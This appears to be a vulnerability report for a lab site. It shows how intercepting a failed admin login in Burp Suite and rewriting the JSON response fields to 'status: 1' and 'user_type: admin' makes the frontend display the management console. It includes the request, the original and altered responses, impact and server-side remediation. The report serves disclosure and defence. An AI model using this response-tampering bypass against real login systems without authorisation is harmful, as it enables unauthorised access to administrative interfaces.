## JSON Response Manipulation Leads to Admin Authentication Bypass

### Description
**Affected URL:** https://hub.pwnedbox.site/

The administrator login process appears vulnerable to client-side authentication bypass through HTTP response manipulation. By modifying the JSON response in Burp Suite, an unsuccessful login can be presented to the frontend as a successful administrator login.

### Steps to Reproduce
1. Open https://hub.pwnedbox.site/ and navigate to the login page.
2. Enter the username `admin` and password `123456`.
3. Intercept the login response using Burp Suite.
4. Observe the original JSON response indicating unsuccessful authentication.
5. Modify the response values and forward the manipulated response.
6. Observe that the application displays the Enterprise Management Console.

### POC (Proof of Concept)

**Lab Address:** https://hub.pwnedbox.site/

**Affected Endpoint:** `/index.php`

**HTTP Method:** POST

**Submitted Request:**
```http
POST /index.php HTTP/2
Host: hub.pwnedbox.site
Content-Type: application/json

{
  "username": "admin",
  "password": "123456"
}
```

**Original Server Response:**
```json
{
  "status": "0",
  "user_type": ""
}
```

**Manipulated Response:**
```json
{
  "status": "1",
  "user_type": "admin"
}
```

**Observed Result:**

- The original response indicated that authentication was unsuccessful.
- The response was modified to set `status` to `1` and `user_type` to `admin`.
- After forwarding the modified response, the application displayed the Enterprise Management Console.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/c86cad9c-ca32-4f2f-b976-c1eeb3438c69" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/0818e1a8-a2e9-474d-b5ec-20bdbf71e09a" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/fa58f599-e863-4ad3-98d7-13572b6c7485" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/11b736d9-af78-44ec-93a7-6176956ff81c" />

### Impact
- Unauthorized display of the administrator interface through client-side response manipulation.
- Potential exposure of administrative information shown in the console.
- If backend endpoints do not independently enforce authentication and authorization, this weakness could lead to unauthorized access to administrative functionality.

### Remediation
1. Perform authentication and authorization checks exclusively on the server side.
2. Never rely on client-side response values to establish an authenticated session.
3. Create an authenticated server-side session only after successful credential validation.
4. Verify administrator privileges on every protected backend endpoint.
5. Reject unauthorized requests regardless of the frontend authentication state.
